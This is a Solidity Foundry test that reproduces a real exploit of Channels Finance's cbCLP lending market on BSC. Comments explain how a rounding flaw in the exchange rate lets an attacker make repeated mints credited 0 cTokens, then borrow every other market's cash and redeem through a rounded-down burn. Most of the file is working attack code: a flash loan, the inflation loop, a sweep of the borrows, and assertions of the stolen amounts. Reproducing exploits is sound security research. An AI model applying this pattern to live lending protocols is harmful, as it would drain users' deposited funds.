// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~250K USD per Cyvers (BUSD 167,200, ETH 6.25, BTCB 0.78, BNB 92.18 and seven other tokens from 11 markets)
// Attacker : https://bscscan.com/address/0xe6f6d3cd38e9bf1e118c8fd1528d303d261ba4f7
// Attack Contract : https://bscscan.com/address/0xc76d615f03b5bceeaa635b44c039352f2a88eaf0
// Vulnerable Contract : https://bscscan.com/address/0xeeb5895a9704d324548adedd6bf432bf4fa9aff5
// Attack Tx : https://bscscan.com/tx/0x3f7de75566289224c5e95a35ee8717ddd6928500227a05c1d83838844c60491d

// @Info
// Vulnerable Contract Code : cbCLP is the Channels Finance (Compound fork) market of the ETH/BTCB PancakeSwap LP, a CErc20Delegator over implementation 0x2bcaba8cc5112f0855f08dfba5b64db224c62fea
// Preparation tx (the 2 cTokens): https://bscscan.com/tx/0x38b3b9109c22933a2d4e96e708217e21acf59279c82ceb2d74e69edb9580dfe1
// Comptroller : https://bscscan.com/address/0x8cd2449ed0469d90a7c4321df585e7913dd6e715
// Same project, 2023-12-30, other markets and attacker : src/test/2023-12/ChannelsFinance_exp.sol
// Alert (no cause given) : https://x.com/CyversAlerts/status/1742501387240387005

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133111571195019312
//
// The cbCLP market had 2 cTokens, both held by the attack contract from a transaction 57 seconds earlier. The market's
// exchange rate is (cash + borrows - reserves) / supply and mint() credits cTokens rounded down, so a deposit smaller
// than one cToken's worth credits 0 cTokens and still keeps the LP in the market: every such mint raises the rate by
// the whole amount. The attack flash-borrows ETH and BTCB from a PancakeSwap V3 pool, adds them to the ETH/BTCB pair
// for 36.79 LP and mints 109 times (1 wei, 2 wei, ... about 1.5x each time, 34.855 LP in total, 0 cTokens credited
// each time) until the 2 cTokens are valued at all that LP. It enters 12 markets and borrows the whole cash of 11 of
// them against the 2 cTokens, then redeemUnderlying()s the 34.855 LP: the market rounds the cTokens to burn down to 1
// although that LP is worth almost 2 cTokens at that rate, and the liquidity check afterwards still values the
// remaining cToken at the rate before the redeem. The LP is burnt back to ETH and BTCB, the flash loan is repaid and
// the borrowed tokens stay with the attack contract; the loans are never repaid.
// This PoC puts its own code at the attack contract's address on the fork of the block before the attack, because the
// 2 cTokens sit on that address. Mint sizes follow from the market's rate and borrow sizes from each market's cash;
// the two LP deposit sizes and the last mint (9.5 LP) are the attack transaction's. The gains of BUSD, ETH, BTCB and
// BNB equal the attack transaction's to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ICToken {
    function mint(uint256) external returns (uint256);
    function borrow(uint256) external returns (uint256);
    function redeemUnderlying(uint256) external returns (uint256);
    function exchangeRateCurrent() external returns (uint256);
    function getCash() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function underlying() external view returns (address);
}

interface IComptroller {
    function enterMarkets(address[] calldata) external returns (uint256[] memory);
}

interface IPancakePair {
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256, uint256);
}

interface IPancakeV3Pool {
    function flash(address, uint256, uint256, bytes calldata) external;
}

contract ChannelsFinance02Attacker {
    IERC20 constant ETH = IERC20(0x2170Ed0880ac9A755fd29B2688956BD959F933F8);
    IERC20 constant BTCB = IERC20(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
    IERC20 constant LP = IERC20(0xD171B26E4484402de70e3Ea256bE5A2630d7e88D); // ETH/BTCB PancakeSwap pair
    ICToken constant C_LP = ICToken(0xeEB5895a9704D324548adEDD6Bf432Bf4Fa9AFf5);
    IComptroller constant COMPTROLLER = IComptroller(0x8Cd2449Ed0469D90a7C4321DF585e7913dd6E715);
    IPancakeV3Pool constant POOL = IPancakeV3Pool(0x4BBA1018b967e59220b22Ca03f68821A3276c9a6); // token0 ETH, token1 BTCB

    uint256 constant ETH_FLASH = 180 ether;
    uint256 constant BTCB_FLASH = 10 ether;
    uint256 constant ETH_TO_LP = 172_376_378_399_333_016_169; // the attack transaction's deposit into the pair
    uint256 constant LAST_MINT = 9.5 ether; // the attack transaction's last mint, when the next full-size one no longer fits
    uint256 constant BTCB_TO_LP = 9_042_767_251_802_143_527;

    // The count is kept in a slot of its own: the original contract's storage is still there under this code.
    bytes32 constant MINTS_SLOT = keccak256("channels.poc.mints");

    receive() external payable {} // the last market, 0x14E1..., is the native BNB market

    function mints() external view returns (uint256 n) {
        bytes32 slot = MINTS_SLOT;
        assembly { n := sload(slot) }
    }

    // markets[0] is cbCLP, the others are borrowed from.
    function attack(address[] calldata markets) external {
        POOL.flash(address(this), ETH_FLASH, BTCB_FLASH, abi.encode(markets));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata data) external {
        require(msg.sender == address(POOL));
        address[] memory markets = abi.decode(data, (address[]));
        // 1. Put most of the flash loan into the ETH/BTCB pair for LP.
        ETH.transfer(address(LP), ETH_TO_LP);
        BTCB.transfer(address(LP), BTCB_TO_LP);
        IPancakePair(address(LP)).mint(address(this));
        LP.approve(address(C_LP), type(uint256).max);

        // 2. Mints that credit 0 cTokens: the largest amount below one cToken's worth, until that no longer fits in the LP in hand.
        uint256 n;
        while (true) {
            uint256 amount = (C_LP.exchangeRateCurrent() - 1) / 1e18;
            bool last = amount > LP.balanceOf(address(this));
            if (last) amount = LAST_MINT;
            require(C_LP.mint(amount) == 0, "mint failed");
            n++;
            if (last) break;
        }
        bytes32 slot = MINTS_SLOT;
        assembly { sstore(slot, n) }

        // 3. Enter all markets and borrow the whole cash of each market except cbCLP.
        COMPTROLLER.enterMarkets(markets);
        for (uint256 i = 1; i < markets.length; i++) {
            ICToken m = ICToken(markets[i]);
            require(m.borrow(m.getCash()) == 0, "borrow failed");
        }

        // 4. Take the LP back: just under 2 cTokens' worth burns 1 cToken.
        require(C_LP.redeemUnderlying(C_LP.exchangeRateCurrent() * 2 / 1e18 - 1) == 0, "redeem failed");

        // 5. Burn all LP back to ETH and BTCB and repay the flash loan.
        LP.transfer(address(LP), LP.balanceOf(address(this)));
        IPancakePair(address(LP)).burn(address(this));
        ETH.transfer(address(POOL), ETH_FLASH + fee0);
        BTCB.transfer(address(POOL), BTCB_FLASH + fee1);
    }
}

contract ChannelsFinance02_exp is BaseTestWithBalanceLog {
    address constant ATTACK_CONTRACT = 0xC76D615F03B5BCEEAa635B44C039352F2A88eAF0;
    ICToken constant C_LP = ICToken(0xeEB5895a9704D324548adEDD6Bf432Bf4Fa9AFf5);
    address constant ETH = 0x2170Ed0880ac9A755fd29B2688956BD959F933F8;
    address constant BTCB = 0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;

    function setUp() public {
        vm.createSelectFork("bsc", 34_900_856 - 1);
        fundingToken = BUSD;
        attacker = ATTACK_CONTRACT; // the profit stays on the attack contract
        vm.label(ATTACK_CONTRACT, "Attack contract");
        vm.label(address(C_LP), "cbCLP (ETH/BTCB LP market)");
    }

    function testExploit() public balanceLog {
        address[12] memory all = [
            0xeEB5895a9704D324548adEDD6Bf432Bf4Fa9AFf5, 0x132e1f408821ABc6Be9E80bCB726b8DB2fDF4588,
            0xebBE3eAE9b7B225978B531645a46e796D3c4ab9B, 0xcCf771bD119ccA767CdEeE70FD20ca1cB8753a35,
            0xB5039F8bCa27893d48222d54626069bA3E9f23D2, 0xb9dDc276F81A179A3c573A899D29F159a41A7b35,
            0xF92696262A9Dc1A4D3E0bCA70DfFDd691e508F44, 0xabe2BfE3c1166297a1b98E947974d9D8ae433453,
            0x4E2d275620987CE9FBEB2489c6310C31BdFcF717, 0x6AECb116e658fDDF5B6E447D5cd5B3DC314be465,
            0x6591e3708A8c35F6cd7017D5ef91aDF46e138fCE, 0x14E134365F754496FBC70906b8611b8b49f66dd4
        ];
        address[] memory markets = new address[](12);
        for (uint256 i = 0; i < 12; i++) markets[i] = all[i];

        require(C_LP.balanceOf(ATTACK_CONTRACT) == 2, "expects the attack contract's 2 cTokens");
        // The 2 cTokens stay where they are: only the code at the address is replaced.
        vm.etch(ATTACK_CONTRACT, address(new ChannelsFinance02Attacker()).code);
        ChannelsFinance02Attacker attacker = ChannelsFinance02Attacker(payable(ATTACK_CONTRACT));

        uint256[12] memory before_;
        for (uint256 i = 1; i < 11; i++) before_[i] = IERC20(ICToken(all[i]).underlying()).balanceOf(ATTACK_CONTRACT);
        uint256 bnbBefore = ATTACK_CONTRACT.balance; // 0.2 BNB sat on the attack contract already
        uint256 ethBefore = IERC20(ETH).balanceOf(ATTACK_CONTRACT);
        uint256 btcbBefore = IERC20(BTCB).balanceOf(ATTACK_CONTRACT);

        attacker.attack(markets);

        emit log_named_uint("0-cToken mints", attacker.mints());
        emit log_named_uint("cTokens held", C_LP.balanceOf(ATTACK_CONTRACT));
        for (uint256 i = 1; i < 11; i++) {
            address u = ICToken(all[i]).underlying();
            emit log_named_decimal_uint(string.concat("gained ", vm.toString(u)), IERC20(u).balanceOf(ATTACK_CONTRACT) - before_[i], 18);
        }
        emit log_named_decimal_uint("BNB", ATTACK_CONTRACT.balance - bnbBefore, 18);
        uint256 busdGain = IERC20(BUSD).balanceOf(ATTACK_CONTRACT);
        uint256 ethGain = IERC20(ETH).balanceOf(ATTACK_CONTRACT) - ethBefore;
        uint256 btcbGain = IERC20(BTCB).balanceOf(ATTACK_CONTRACT) - btcbBefore;
        emit log_named_decimal_uint("BUSD", busdGain, 18);
        emit log_named_decimal_uint("ETH", ethGain, 18);
        emit log_named_decimal_uint("BTCB", btcbGain, 18);

        // The attack transaction's sweep to the attacker (logs 1059-1061), which equals what was left.
        assertEq(attacker.mints(), 109);
        assertEq(ATTACK_CONTRACT.balance - bnbBefore, 92_177_369_230_347_281_750); // the market's whole cash, as in the transaction
        assertEq(busdGain, 167_200_037_308_288_584_832_917);
        assertEq(ethGain, 6_253_436_966_892_239_650);
        assertEq(btcbGain, 775_240_600_483_269_436);
    }
}
